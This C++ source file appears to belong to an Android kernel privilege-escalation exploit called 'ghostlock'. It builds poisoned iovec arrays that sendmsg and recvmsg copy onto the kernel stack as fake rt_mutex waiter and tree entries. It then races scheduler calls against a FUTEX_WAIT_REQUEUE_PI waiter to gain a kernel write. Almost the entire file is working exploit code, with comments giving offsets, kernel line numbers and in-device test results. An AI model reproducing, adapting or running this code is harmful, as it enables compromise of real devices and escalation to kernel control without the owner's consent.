#include "route/select_stack_route.h"

#include <unistd.h>

#include <cstdarg>
#include <cstdio>
#include <utility>

#include "session/runtime_config.h"

using namespace ghostlock;

namespace ghostlock::route::select_stack {
    void build_lock_poison_iovecs(
        PoisonIovecs &out, uint64_t waiter_task,
        uint64_t fake_lock,
        uint32_t prio) noexcept {
        /* iov[0].iov_len carries the task field: the walk's
         * rt_mutex_adjust_prio -> rt_mutex_setprio only takes the early bail
         * (sched/core.c:3801, pi_top_task == pi_task && prio == p->prio) when
         * this value equals the craft's fake_task.pi_top_task. v18.21: BOTH
         * must be fake_task (the craft alias) — the old slide_init_task()
         * value is an image-phys alias and kernel_phys_load is NOT
         * kernel-attested (wrong in vivo, 2/2 boots, probe-s2 v18.20): a
         * bogus pi_task skips the bail and drives the scheduler over the
         * fake task = the instant death of gate #22. The probe-proven
         * configuration survives with LANDED (v18.20 §8). */
        out.entries[0].iov_base = nullptr;
        out.entries[0].iov_len = waiter_task;
        out.entries[1].iov_base = reinterpret_cast<void *>(fake_lock);
        out.entries[1].iov_len = prio;
        out.entries[2].iov_base = nullptr;
        out.entries[2].iov_len = 16;
    }

    void build_tree_poison_iovecs(
        TreePoisonIovecs &out, uint64_t craft_alias, uint64_t waiter_task) noexcept {
        /* iov[k] lands at waiter-0x48+16k (sendmsg iovstack = S0-0x1e8):
         * entries 0-3 fill the below-struct padding with zeros; entries 4-7
         * plant tree_entry {pc=craft+0x100, right=0, left=craft+0x108} and
         * pi_tree_entry {pc=craft+0x100, right=0, left=0}. The erase of that
         * node stays inside the craft page (rb_left = the relink slot; the
         * parent read *(craft+0x110) is the unfilled W1 FOPS zone = 0).
         * entry[7].iov_len (task) is re-planted by the recvmsg carrier with
         * the same waiter_task value (fake_task — see
         * build_lock_poison_iovecs). */
        for (size_t i = 0; i < 4; i++) {
            out.entries[i].iov_base = nullptr;
            out.entries[i].iov_len = 0;
        }
        out.entries[4].iov_base = nullptr;
        out.entries[4].iov_len = craft_alias + 0x100; /* tree_entry.pc */
        out.entries[5].iov_base = nullptr;            /* tree_entry.rb_right */
        out.entries[5].iov_len = craft_alias + 0x108; /* tree_entry.rb_left */
        out.entries[6].iov_base = reinterpret_cast<void *>(craft_alias + 0x100); /* pi.pc */
        out.entries[6].iov_len = 0;                   /* pi.rb_right */
        out.entries[7].iov_base = nullptr;            /* pi.rb_left */
        out.entries[7].iov_len = waiter_task;         /* task (recvmsg re-plants it) */
    }

    SelectStackRoute::SelectStackRoute(
        race::PiRace *race_context, const memory::WriteRequest *route_request,
        const profile::TargetProfile &profile_value,
        profile::SelectStackLayout route_layout,
        const std::array<int32_t, 3> &stdio_backup_value) noexcept
        : race(race_context),
          request(route_request),
          profile(profile_value),
          layout(route_layout) {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            stdio_backup[fd] = support::BorrowedFd(stdio_backup_value[fd]);
        }
        status.code = ROUTE_RETRYABLE;
    }

    SelectStackRoute::SelectStackRoute(
        SelectStackRoute &&other) noexcept
        : race(other.race),
          request(other.request),
          profile(other.profile),
          layout(other.layout),
          poison(other.poison),
          poison_msg(other.poison_msg),
          tree_poison(other.tree_poison),
          tree_msg(other.tree_msg),
          block_msg(other.block_msg),
          poison_ready(other.poison_ready),
          tree_ret(other.tree_ret),
          poison_ret(other.poison_ret),
          poison_errno(other.poison_errno),
          block_ret(other.block_ret),
          block_errno(other.block_errno),
          sock(std::move(other.sock)),
          sock_peer(std::move(other.sock_peer)),
          consumer_stuck(other.consumer_stuck),
          calls(other.calls),
          successes(other.successes),
          lab_fd(other.lab_fd),
          status(other.status) {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            stdio_backup[fd] = other.stdio_backup[fd];
        }
    }

    int32_t SelectStackRoute::fail(int32_t step, int32_t error_number) noexcept {
        status.step = step;
        status.error_number = error_number;
        return -1;
    }

    void SelectStackRoute::disarm() noexcept {
        race->consumer_go.store(0);
        if (race->consumer_inflight.load() != 0) {
            for (int32_t i = 0;
                 i < 2000 && race->consumer_inflight.load() != 0;
                 i++) {
                usleep(1000);
            }
            consumer_stuck = race->consumer_inflight.load() != 0;
        }
        status.kernel_disarmed = !consumer_stuck;
    }

    void SelectStackRoute::retain_for_process_lifetime() noexcept {
        /* A stuck consumer may still walk this thread's kernel stack region, so
         * the poison socketpair is handed to the process lifetime instead of
         * being closed under it. */
        (void) sock.release_to_process_lifetime("iovstack consumer stuck");
        (void) sock_peer.release_to_process_lifetime("iovstack consumer stuck");
    }

    void SelectStackRoute::destroy() noexcept {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            if (stdio_backup[fd].valid())
                dup2(stdio_backup[fd].get(), static_cast<int32_t>(fd));
        }
        if (consumer_stuck) {
            (void) fail(34, block_errno);
            status.code = ROUTE_DIRTY_FAILURE;
            retain_for_process_lifetime();
            return;
        }
        sock.reset();
        sock_peer.reset();
        status.userspace_clean = 1;
        if (status.code != ROUTE_OK && status.kernel_disarmed) {
            status.code = ROUTE_FALLBACK_SAFE;
        }
    }
} // namespace ghostlock::route::select_stack

#if defined(__ANDROID__)
#include "common.h"

#include <array>
#include <ctime>
#include <sys/socket.h>
#include <sys/time.h>

#include "kernel/target.h"
#include "session/exploit_session.hpp"

#include "route/route_lifecycle.hpp"
#include "route/select_stack_route.h"
#include "route/tcp_zerocopy_route.h"

using namespace ghostlock;

namespace ghostlock::route {
    static double fops_elapsed_ms(struct timespec *ref) {
        return runtime_time::runtime_elapsed_ms(ref);
    }

    } // namespace ghostlock::route

#include <fcntl.h>
#include <unistd.h>

namespace ghostlock::route {
    /* v18.13 lab: log espejo del route a archivo en device. El stream PTY
     * muere con el bite (gotcha v18.3/4KB) y el resultado del route es EL
     * discriminador post-mortem. Diseño: open append una vez por contexto;
     * write+fsync por línea; SOLO fuera de la ventana de carrera (antes del
     * poison y después del bloque); cualquier fallo deshabilita el log sin
     * tocar la ruta. */
    void select_stack::SelectStackRoute::lab_log(const char *fmt, ...) noexcept {
        if (lab_fd == -1) return;
        if (lab_fd == -2) {
            std::array<char, 320> path{};
            snprintf(path.data(), path.size(), "%s/route-select.log",
                     config::runtime_config_snapshot().home_dir.c_str());
            lab_fd = open(path.data(), O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC,
                          0666);
            if (lab_fd < 0) {
                lab_fd = -1;
                return;
            }
        }
        char line[256];
        va_list ap;
        va_start(ap, fmt);
        int n = vsnprintf(line, sizeof(line), fmt, ap);
        va_end(ap);
        if (n > 0) {
            (void) write(lab_fd, line, static_cast<size_t>(n));
            (void) fsync(lab_fd);
        }
    }
} // namespace ghostlock::route


namespace ghostlock::route {
    /* Consumer pacing between sched_setattr calls: the compact ladder
     * (U01/SELECT-01) is kept as-is; the poison is already planted when the
     * window opens, so pacing only spreads the walk triggers. */
    static uint32_t route_delay_usec(const select_stack::SelectStackRoute *context,
                                int32_t attempt) {
        if (!context->layout.compact_waiter.value_or(0)) {
            (void) attempt;
            return context->profile.select_enter_delay_us();
        }
        const uint32_t seed = context->profile.select_enter_delay_us();
        static constexpr std::array<uint32_t, 8> delays = {
            50000, 30000, 70000, 10000, 100000, 150000, 20000, 120000,
        };
        const uint32_t ladder = delays[static_cast<size_t>((attempt - 1) % 8)];
        return attempt == 1 && seed != 0 ? seed : ladder;
    }

    static std::array<int32_t, 3> standard_io_backup = {-1, -1, -1};

    void reserve_standard_io(void) {
        for (int32_t fd = 0; fd < static_cast<int32_t>(standard_io_backup.size()); fd++) {
            if (standard_io_backup[static_cast<size_t>(fd)] >= 0) continue;
            int32_t backup = fcntl(fd, F_DUPFD, PSELECT_ROUTE_NFDS + 64);
            if (backup < 0) {
                pr_warning("standard io backup failed fd=%d errno=%d\n", fd, errno);
            } else {
                standard_io_backup[static_cast<size_t>(fd)] = backup;
            }
        }
    }
} // namespace ghostlock::route

namespace ghostlock::route::select_stack {
    int32_t SelectStackRoute::prepare() noexcept {
        if (!(session::g_exploit_session.heap.current.base) || !(session::g_exploit_session.heap.current.fake_lock) || !
            (session::g_exploit_session.
                heap.current.fake_fops)) {
            pr_warning("iovstack route missing kernel page base=%016zx lock=%016zx "
                       "fops=%016zx\n", (session::g_exploit_session.heap.current.base),
                       (session::g_exploit_session.heap.current.fake_lock),
                       (session::g_exploit_session.heap.current.fake_fops));
            return fail(30, 0);
        }
        int32_t fds[2];
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, fds) != 0) {
            return fail(31, errno);
        }
        sock.reset(fds[0]);
        sock_peer.reset(fds[1]);

        /* SO_RCVTIMEO bounds the in-kernel block window: it must outlast the
         * whole consumer burst (max_calls x delay) plus the profile timeout as
         * margin, so the waiter thread never returns from recvmsg #2 while a
         * sched_setattr burst is still pending on a live poison. */
        const uint32_t delay_usec = route::route_delay_usec(this, 1);
        uint64_t burst_usec = static_cast<uint64_t>(
                                  session::g_exploit_session.profile.select_consumer_max_calls()) *
                              (static_cast<uint64_t>(delay_usec) + 2000U);
        uint64_t window_usec = burst_usec +
                               session::g_exploit_session.profile.select_timeout_us();
        struct timeval rcv_timeout = {
            .tv_sec = static_cast<time_t>(window_usec / 1000000U),
            .tv_usec = static_cast<suseconds_t>(window_usec % 1000000U),
        };
        if (setsockopt(sock.get(), SOL_SOCKET, SO_RCVTIMEO, &rcv_timeout,
                       sizeof(rcv_timeout)) != 0) {
            return fail(32, errno);
        }

        /* v18.21: the task pointer must be fake_task (craft alias) — the
         * probe-proven configuration (v18.20: LANDED in vivo). The old
         * slide_init_task() is an image-phys alias and kernel_phys_load is
         * wrong in vivo (2/2 boots) = pointer to random DRAM. */
        build_lock_poison_iovecs(poison,
                                 session::g_exploit_session.heap.current.fake_task,
                                 session::g_exploit_session.heap.current.fake_lock,
                                 static_cast<uint32_t>(kernel::FAKE_WAITER_PRIO));
        /* recvmsg #1: the lock-side poison carrier. Kernel-alias iov[1].
         * .iov_base fails access_ok AFTER rw_copy_check_uvector's
         * copy_from_user, so the copy lands and the syscall returns EFAULT. */
        poison_msg = {};
        poison_msg.msg_iov = poison.entries.data();
        poison_msg.msg_iovlen = 3;
        /* sendmsg #1: the tree-side poison carrier (same copy-then-validate
         * semantics through the shared copy_msghdr_from_user path). */
        build_tree_poison_iovecs(tree_poison,
                                 session::g_exploit_session.heap.current.fake_lock,
                                 session::g_exploit_session.heap.current.fake_task);
        tree_msg = {};
        tree_msg.msg_iov = tree_poison.entries.data();
        tree_msg.msg_iovlen = 8;
        /* recvmsg #2: the in-kernel block. An empty iovec skips
         * rw_copy_check_uvector's copy entirely (nr_segs == 0, fs/read_write.c
         * :768), so the blocked chain re-writes nothing on the poisoned stack
         * region; it parks in sock_recvmsg with SO_RCVTIMEO. */
        block_msg = {};
        block_msg.msg_iov = nullptr;
        block_msg.msg_iovlen = 0;
        poison_ready = 1;

        pr_info("iovstack route setup lock=%016zx task=%016zx prio=%u "
                "target=%016zx window_us=%llu\n",
                session::g_exploit_session.heap.current.fake_lock,
                session::g_exploit_session.heap.current.fake_task,
                static_cast<unsigned>(kernel::FAKE_WAITER_PRIO),
                request->target,
                (unsigned long long) window_usec);
        /* v18.13 lab: la línea de setup también al archivo fsync'd — es el
         * último evento fiable si el kernel muere dentro del walk. */
        lab_log("route setup target=%016zx lock=%016zx w0=%016zx task=%016zx\n",
                request->target,
                session::g_exploit_session.heap.current.fake_lock,
                session::g_exploit_session.heap.current.fake_w0,
                session::g_exploit_session.heap.current.fake_task);
        return 0;
    }

    route::RouteStatus SelectStackRoute::execute() noexcept {
        struct timespec route_t0;
        clock_gettime(CLOCK_MONOTONIC, &route_t0);
        int32_t calls_total = 0;
        int32_t successes_total = 0;

        race->consumer_calls.store(0);
        race->consumer_success.store(0);
        race->consumer_stop.store(0);
        race->route_delay_usec.store(route::route_delay_usec(this, 1));

        /* Everything between the sendmsg poison and recvmsg #2 entering the
         * kernel must stay syscall-free: any syscall re-enters this thread's
         * kernel stack from S0 and would overwrite the poison. The consumer
         * arm below is a user-space atomic store; msg fields were built in
         * prepare(). */
        lab_log("pre-poison attempt=1/1\n");
        errno = 0;
        tree_ret = static_cast<int32_t>(
            sendmsg(sock.get(), &tree_msg, 0));
        poison_ret = static_cast<int32_t>(recvmsg(sock.get(), &poison_msg, 0));
        poison_errno = errno;
        /* No syscall, no logging until the block window closes. */
        race->consumer_go.store(1);
        errno = 0;
        block_ret = static_cast<int32_t>(recvmsg(sock.get(), &block_msg, 0));
        block_errno = errno;
        race->consumer_go.store(0);

        pr_info("iovstack poison tree=%d poison=%d errno=%d block ret=%d "
                "errno=%d +%.0fms\n", tree_ret, poison_ret, poison_errno,
                block_ret, block_errno, route::fops_elapsed_ms(&route_t0));
        lab_log("post-walk tree=%d poison=%d/%d block=%d/%d\n", tree_ret,
                poison_ret, poison_errno, block_ret, block_errno);

        const int32_t consumer_calls_now = race->consumer_calls.load();
        const int32_t consumer_success_now = race->consumer_success.load();
        calls_total += consumer_calls_now;
        successes_total += consumer_success_now;
        if (tree_ret >= 0 || poison_ret >= 0) {
            /* A successful carrier means the copy never landed where the
             * kernel-alias iovec demanded: the poison carrier is broken. */
            (void) fail(33, poison_errno);
        } else if (consumer_calls_now > 0 && consumer_success_now > 0) {
            status.code = ROUTE_OK;
            status.step = 0;
            status.error_number = 0;
        } else {
            (void) fail(35, block_errno);
        }
        calls = calls_total;
        successes = successes_total;
        /* v18.13 lab: cierre del route al archivo. */
        lab_log("route done status=%d step=%d errno=%d calls=%d success=%d\n",
                status.code, status.step, status.error_number, calls,
                successes);
        return status;
    }
} // namespace ghostlock::route::select_stack

namespace ghostlock::route {
    route::RouteStatus do_pselect_fake_lock_route(const memory::WriteRequest *request) {
        /* Design M: the select-stack middleware now carries the iovstack
         * poison (recvmsg pair) instead of the pselect fd_set spray; the
         * wire identity (RouteKind::SelectStack) and this entry symbol are
         * unchanged. The route runs on the waiter thread: same kernel-stack
         * S0 as its ghosted FUTEX_WAIT_REQUEUE_PI. */
        select_stack::SelectStackRoute context(
            &session::g_exploit_session.race, request, session::g_exploit_session.profile,
            session::g_exploit_session.profile.select_stack_layout(),
            standard_io_backup);
        /* v18.13 lab: separador de rondas en el log espejo. */
        context.lab_log("route begin\n");
        const route::RouteStatus status = run_route_lifecycle(context);
        if (context.status.code == ROUTE_DIRTY_FAILURE &&
            context.status.step == 34) {
            pr_error("iovstack consumer still inflight; leaking route fds\n");
        }

        pr_info("iovstack route done calls=%d success=%d status=%d clean=%d/%d "
                "step=%d errno=%d\n", context.calls, context.successes,
                context.status.code, context.status.userspace_clean,
                context.status.kernel_disarmed, context.status.step,
                context.status.error_number);
        return status;
    }
} // namespace ghostlock::route
#endif // __ANDROID__